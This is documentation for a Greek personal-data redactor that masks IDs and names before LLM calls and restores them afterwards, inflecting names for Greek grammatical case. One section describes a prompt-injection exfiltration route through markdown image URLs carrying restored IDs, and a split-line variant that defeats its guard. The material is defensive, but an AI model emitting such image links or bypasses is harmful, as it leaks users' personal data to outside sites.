# Redact and restore

`find_ids` finds Greek ΑΦΜ, ΑΜΚΑ, IBAN, phone numbers and emails in a string and returns their positions:

```python
>>> from greek_pii_redactor.rules import find_ids
>>> find_ids("ΑΦΜ 123456783, τηλ. 6912345678, giorgos@example.gr")
[Span(start=4, end=13, kind='AFM'), Span(start=20, end=30, kind='PHONE'), Span(start=32, end=50, kind='EMAIL')]
```

ΑΦΜ, ΑΜΚΑ and IBAN are only reported when their check digit is right, so a mistyped number is left alone. Phone numbers have no check digit, so any 10-digit number with the right start counts: 69 for a mobile or an area code from the EETT numbering plan for a landline, after an optional +30 or 0030. So the budget code 2420403001 is left alone, because 2420 isn't an area code, but 2120201001 is hidden, because every number starting with 21 is in Athens. A landline with a typo in its area code is left alone too. The +30 or 0030 may be in brackets, and so may the area code, written with the next digit: (210) 1234567 in Athens, (2310) 123456 in Thessaloniki and five other cities, and five digits like (22410) 12345 for the rest. The year in a reference like (2012) 755-767 isn't an area code. A mobile may also be written one digit at a time (6 9 3 4 5 8 3 0 5 9), but the ages 6-9 10-12 13-15 aren't a phone. Dots are taken only in 3.3.4 or 4.3.3 groups (694.123.4567, 2310.688.111), because amounts and dates with a time are written with dots in other groups, such as 2.310.678.901 and 26.10.12.10.50. So 69.41.23.45.67 isn't found. No ΑΦΜ, ΑΜΚΑ or phone may touch another digit, directly or across a dot or comma, because digits joined that way are one number, a decimal or an amount: 37.2101234567 and 123456783,50 € give nothing. A list needs a space after the comma, so 2101234567, 6912345678 is two phones and 2101234567,6912345678 is none. Any number with one of these starts and groupings is hidden as a phone whatever it really is, even a row of table numbers like 21 22 23 24 25. Spaces or hyphens may split a ΑΦΜ or ΑΜΚΑ into groups of at least 3 digits (291 417 771, 11029 831705), and an IBAN may be in lowercase, with spaces or hyphens between its groups. Dots aren't taken in a ΑΦΜ or ΑΜΚΑ, because amounts are written with them, and neither are shorter groups, because about 1 in 10 dates and times written like 12-01-2024 9:30 pass the ΑΦΜ check. Other split numbers still get hidden by mistake: about 1 in 10 with 9 digits pass the ΑΦΜ check, such as the year and postcode 2015 73691, the table row 929 716 250 or the amount 425 679 554, and about 1 in 100 postcodes followed by a 6-digit number, such as 19055 194187, pass as a ΑΜΚΑ. An email may have `[at]` or `(at)` in any case for @, with or without a space on each side (`info [at] eg.gov.gr`). So English like `worked (at) Amazon.com` is hidden as an email too. Digits from other scripts, such as fullwidth `６９` or Arabic-Indic `٦٩`, are read as 0-9, and fullwidth Latin letters (`ＧＲ` in an IBAN) as A-Z and a-z.

`redact` swaps what it finds for placeholders and `restore` puts it back in the LLM's reply:

```python
>>> from greek_pii_redactor.redact import redact, restore
>>> text, mapping = redact("ΑΦΜ 123456783, τηλ. 6912345678, giorgos@example.gr")
>>> text
'ΑΦΜ [AFM_1], τηλ. [PHONE_1], [EMAIL_1]'
>>> restore("Έλαβα: " + text, mapping)
'Έλαβα: ΑΦΜ 123456783, τηλ. 6912345678, giorgos@example.gr'
```

The same ID written two ways, such as 291 417 771 and 291-417-771, gets one placeholder, and `restore` writes it back the first way.

For a reply that arrives in pieces there is `Restorer(mapping)` in the same module. `feed(piece)` returns the restored text up to anything that may still become a placeholder, and `finish()` returns the rest at the end of the reply.

Pass `redact` a name detector as its second argument to replace names too, for example the tagger from `load_tagger` in `greek_pii_redactor.tagger` (see [the name tagger](name-tagger.md)). The same person in different Greek cases gets one placeholder (`[PERSON_1]` for Νίκος and Νίκου).

## Greek cases

On restore, the word before the placeholder (an article, a title like κυρίου, or a greeting like Καλημέρα) sets the case. If the input never had that case, restore builds it with the rules in `inflect.py`: Νίκος Παπαδόπουλος seen, «του [PERSON_1]» gives «του Νίκου Παπαδοπούλου» and «Καλημέρα, [PERSON_1]» gives «Καλημέρα, Νίκο Παπαδόπουλε». A genitive like Αλεξάνδρου doesn't show whether the accent moved, so it is looked up in Faker's el_GR names (Αλέξανδρος). Where neither gives an answer (an unlisted name like Ζβόρκανου), restore uses the first form seen.

The abbreviated titles κ., κα, κα. and κας, in lowercase, are skipped when they stand between an article or greeting and the name: «του κ. [PERSON_1]» gives «του κ. Νίκου Παπαδοπούλου», and in the input «του κ. Νίκου Παπαδοπούλου» counts as a genitive after a title. A capital Κ. is not skipped, because before a surname it is usually a first-name initial.

A lone name the input had after a title is taken as a surname, unless Faker lists it as a first name and not as a surname («Ο κύριος Νίκος», then «κύριε Νίκο»), or it is a woman's in -ω/-ώ (Κατίγκω).

With `--names-dir` (in code, `restore(reply, mapping, load_names(names_dir))` from `names.py`), the forms come from the case tables in Greek Wiktionary. For a name not in them they come from a classifier trained on those tables by `train/train_inflection.py`, or from the rules where the classifier is unsure. `eval/download_names.py` downloads the tables first.

`python eval/inflection.py --seed 7 --count 500` restores 1242 names, each seen once in the input in one case and asked for in the reply in another. 0.0% come out in the wrong case, against 53.5% when restore only picks among the forms seen in the input. Its names are drawn from the same Faker lists the genitive lookup uses, so it says nothing about a genitive in -ου of a name they don't have. The expected forms come from the same rules restore uses, so this measures choosing and building the case, not whether the rules' Greek is right; `eval/wiktionary.py` checks the rules against Wiktionary's tables.

The LLM sometimes drops the brackets, for example in a markdown table (`| PERSON_1 | AFM_1 |`). Restore takes a placeholder without brackets too, in capitals and as a whole word: «Ο PERSON_1 ήρθε» gives «Ο Νίκος Παπαδόπουλος ήρθε». `my_PHONE_1`, `afm_1`, `AFM 1` and `PERSON_10` with only `PERSON_1` in the mapping are left alone. The cost is that the user's own text of that shape is replaced too: if a request has a phone number and also a `PHONE_1` of its own (a variable in pasted code, say), a reply that repeats `PHONE_1` gets the number there.

A placeholder that isn't in the mapping (the LLM made it up, or the CLI got the wrong mapping file) comes back without its brackets, as `PERSON_7`, and one without brackets comes back as it is. So does any placeholder, with or without brackets, whose line, up to the placeholder, has `//`, `www.`, `http:`, `https:` (any case), `](` or `<` in it once HTML entities like `&#47;` are decoded and `\` is read as `/` or left out (`http\:` counts as `http:`). So does every placeholder after the first `<` in the reply that is followed by an ASCII letter, `!`, `?` or `/`, as at the start of an HTML tag, comment or end tag: `<img src="https://x.gr/p.png?d=` on one line and `[AFM_1]">` on the next gives `AFM_1`, because browsers drop line breaks from a URL. A chat UI that renders markdown can load an image by itself, so without this a prompt injection in a pasted document could get the reply to send a restored value to any site (`![x](https://x.gr/p.png?d=[AFM_1])` gives `?d=AFM_1`).

The cost is that a name or ID after a link, a web address, a `//` or a `<` on the same line comes back as a placeholder too: «Δες https://x.gr/a, ο [PERSON_1] ήρθε» gives `PERSON_1`, and so do HTML tags like `<p>Αγαπητέ [PERSON_1],</p>` and lines like «Αν 3 < 5 τότε ο [PERSON_1] κερδίζει» or «1//2: [PERSON_1]». An ID that is part of a web address in your own text is hidden too and isn't put back: `https://example.gr/doc/2101234567/view` comes back as `https://example.gr/doc/PHONE_1/view`, which no longer opens the page. After the first `<` followed by an ASCII letter, `!`, `?` or `/`, names and IDs stay as placeholders for the rest of the reply, in HTML and in code: `<p>Γεια</p>` on the first line is enough, and so are `#include <stdio.h>`, `List<Integer>` or `if a<b:` in code and an address like `<info@x.gr>`. A placeholder before it, or on a later line than a URL, is restored as usual. This isn't a full defence against a prompt injection written to get around it: `![x](` on one line and `x.gr/p.png?d=[AFM_1])` on the next is restored, though that image loads from the chat page's own site.

The known cases where restore gets the Greek wrong are listed below.

## Known limits

### Without a names dir

- Restore builds the case a reply needs from the forms seen in the input and the rules in `inflect.py`, so the Greek can still be wrong where the rules can't tell:
  - A seen genitive in -ου gives the nominative by rule for -όπουλου/-οπούλου and, for a first name, for 2 syllables (Νίκου), -ίου (Γεωργίου) and -αίου (Ματθαίου). Any other is looked up in Faker's male names in -ος: a first name among first names and surnames, a surname among surnames only, so that «Γιάννη Γεωργίου» keeps its surname. A surname that isn't in that list stays genitive («κυρίου Βενιζέλου»), and so does an unlisted first name.
  - The folk first names Σπήλιος and Στέλλιος are read as learned.
  - A lone female name in -η, -ή or -ά that Faker doesn't list as a first name only is left as it is.
  - Surname-first order (Παπαδοπούλου Μαρία).
  - Latin-script names have no rules, so they use the seen forms.
  - When nothing can be derived, restore uses the first form seen.
- A first name of 4+ syllables in paroxytone -ος gets the vocative -ε (Κωνσταντίνε). For some (Λεονάρδο/Λεονάρδε, Βενιζέλο/Βενιζέλε) both are in use and -ε is chosen.
- When the genitive moves the accent onto ι or υ after a vowel, the diaeresis is lost: Βάιος gives Βαίου (Βαΐου is right).

### With a names dir

Each token's forms come from the Wiktionary lexicon, or for a name not in it from the classifier, and from the rules where the classifier is less than `FORWARD_THRESHOLD` (in `names.py`) sure. Seen forms the lexicon lists are read back from it: «του Αλεξάνδρου» gives «Ο Αλέξανδρος», Σπήλιος gives «του Σπήλιου», Βενιζέλος «Καλημέρα, Βενιζέλο» and Κρέων «του Κρέοντα». A male surname in -ου that Faker lists as one stays as it is in the genitive: «του κυρίου Σακελλαρίου» gives «Ο κύριος Σακελλαρίου».

A form not in the lexicon is read back by the rules when they give a known name, one in the lexicon or in Faker's el_GR lists («κύριε Γιαννακέα» gives «Ο κύριος Γιαννακέας»). Otherwise the classifier reads it back when it is at least `READ_BACK_THRESHOLD` (in `names.py`) sure, and the rules when it is less sure («κύριε Ζβορκέα» gives «Ο κύριος Ζβορκέας»). A one-syllable word, such as the «του» in «Ιωάννη του Θεολόγου», is always left to the rules. A name from the classifier that is not known gives way to a known name spelt the same without accents whose form by the rules is the one seen: «του Φιλαρέτου» gives «Ο Φιλάρετος», not Φιλαρέτος.

- A surname in -ός that is not in the lexicon, where its -ούς twin is, has its genitive -ού read back as the twin. With the `--holdout 0.1 --seed 7` build, Ντουρουντού gives Ντουρουντούς; the `--holdout 0` build lists both, so the rules' Ντουρουντός is used.
- A male surname in -ου that neither the lexicon nor Faker knows, and that the rules can't read back, can be given a misspelt nominative by the classifier when it is at least `READ_BACK_THRESHOLD` sure. With the `--holdout 0.1 --seed 7` build, «του κυρίου Χατζηκοκκίνου» gives «Ο κύριος Χατζηκοκκίνος»; the `--holdout 0` build lists the name, so it gives «Ο κύριος Χατζηκόκκινος».

### Either way

- Two forms of one person with no article before them (a bare nominative and a bare genitive) can't be told apart in the reply, so `restore` of the redacted text may not give the input back exactly.
- A word before the placeholder that is not an article, title or greeting, or other words between them («του φίλου μου [PERSON_1]»), make restore use the first form seen. A number counts as a word.
- A name the input has after such a word («καθηγητής Νίκος», «και Μαρία») gives a nominative only if its first token ends like one: in -ς for a man, not in -ς for a woman. A genitive in -ς passes for a man's nominative: «ο γιος Κίμωνος» and «τον [PERSON_1]» give «τον Κίμωνο».
- A name seen after punctuation with no greeting (often a vocative: «Ευχαριστώ, Νίκο Παπαδόπουλε») counts as a nominative and wins over a seen genitive: with «Το σπίτι του Νίκου Παπαδοπούλου.» also seen, «Ο [PERSON_1]» restores as «Ο Νίκο Παπαδόπουλε». After a greeting («Καλημέρα, Νίκο») the case is read as a vocative.
- A man's genitive in -ου or -ους after a title is never read as a first name, because it is often a surname that never changes (Γεωργίου, Χαραλάμπους). So «του κυρίου Περικλέους» stays genitive, and so does «του κυρίου Νίκου» without a names dir.
- A man and a woman with one surname are two people when the words before them give different genders. Only a nominative or accusative article, a title (κύριος, κυρίας) or Αγαπητέ and Αγαπητή give one, and κ. or κα after such an article or greeting takes its gender: «ο κύριος Παπαδόπουλος» and «η κυρία Παπαδοπούλου», «ο κ. Παπαδόπουλος» and «η κα Παπαδοπούλου», «τον Παπαδόπουλο» and «την Παπαδοπούλου», or «ο Παπαδόπουλος» and «η Παπαδοπούλου» are two people. A του or της gives none, even before κ. or κα, because it can be a possessive («η σύζυγός του Μαρία Παπαδοπούλου», «ο σύζυγός της κ. Νίκος Παπαδόπουλος»). So a man and a woman still merge when either has no gendered word before it and the tokens are identical or her surname is a case of his: «του Νίκου» and «η Νίκου», «του Κώστα» and «η Κώστα», «του κ. Παπαδόπουλου» and «της κας Παπαδοπούλου», «Κώστα,» and «η Κώστα». Surnames spelled differently (Παπαδόπουλος, Παπαδόπουλλος) are separate people. The rare genitive Γιάννου is not matched with Γιάννης.
- A name seen only after a possessive is read as if the possessive were its article: «η σύζυγός του Μαρία Παπαδοπούλου» and «Η [PERSON_1]» give «Η Μαρίας Παπαδόπουλος».
- A man's name of two or more words is left unchanged in every case when its last word ends like no Greek surname (Κέρι, Σμιτ, Κόλλινς, Κλίντον): «Τζων Κέρι» stays as it is after «του». The exception is a first word that ends in -ς or -ων and doesn't itself end like no Greek surname: Πάρις and Βύρων are inflected, Τζων and Τζέιμς are not. Other Greek-script foreign names are inflected like Greek ones (Τόμας Μίλερ gives Τόμα Μίλερ).
- Such a name seen in another case counts as its own nominative only when the first word ends like no Greek surname too (Χάρι Κέρι). The genitive and accusative of a Greek name in -ις end that way, so «του Πάρι Κέρι» gives «Ο Πάρι Κέρι». Otherwise it is read back like a Greek name: «τον Γιώργο Κέρι» gives «Ο Γιώργος Κέρις», and «του Αδόλφου Χίτλερ» stays genitive.

How restore reads a name depends on how it was written (the lists are Faker's el_GR names):

- Lowercase with an accent: inflected from it («Ο Νίκος», «του [PERSON_1]» gives «του Νίκου»).
- Capitals, with or without an accent: inflected as lowercase and written back in capitals, with an accent only where one was seen («Ο ΝΊΚΟΣ» gives «ΝΊΚΟΥ», «Ο ΝΙΚΟΣ» gives «ΝΙΚΟΥ»).
- No accent and in the lists: the accent is taken from the list but not written (the vocative of «Νικος» is «Νικο»). A name listed with two accents that give different text (Ιωνα: «Ίωνα» or «Ιωνά») stays as seen.
- No accent and not in the lists: tried with the accent on each of the last three syllables, used only if all agree. Where they don't, a first name's -ος vocative is -ο («Ζβορκος» gives «Ζβορκο», not «Ζβορκε»; without a names dir «Παμφιλος» gives «Παμφιλο», where «Πάμφιλε» is right). Without a names dir a surname's -ος vocative is -ε wherever the accent is (-άκος aside), so all readings agree («κύριε Ζβορκε», «Νίκο Ζβορκε»); with a names dir these come out the same. Otherwise the name is inflected as written, with no accent («Ζβορκια» and «της» give «Ζβορκιας»). The accents aren't all tried when they give more than `MAX_ACCENT_READINGS` (150, in `redact.py`) readings together (five such words of three or more syllables give 243), because trying them all took seconds at ten words. Then a word in the lists still gets its listed accents and every other word is inflected as written. Without a names dir that gives every unlisted word in -ος the -ε vocative («ΝΙΚΟΣ ΖΒΟΡΚΟΣ» followed by four long unaccented surnames gives «ΝΙΚΟ ΖΒΟΡΚΕ ... ΜΠΟΥΡΔΕΛΑΚΕ»).
- Capitals mixed with lowercase, other than a leading capital (ΝΙΚΟς): the name stays as seen.
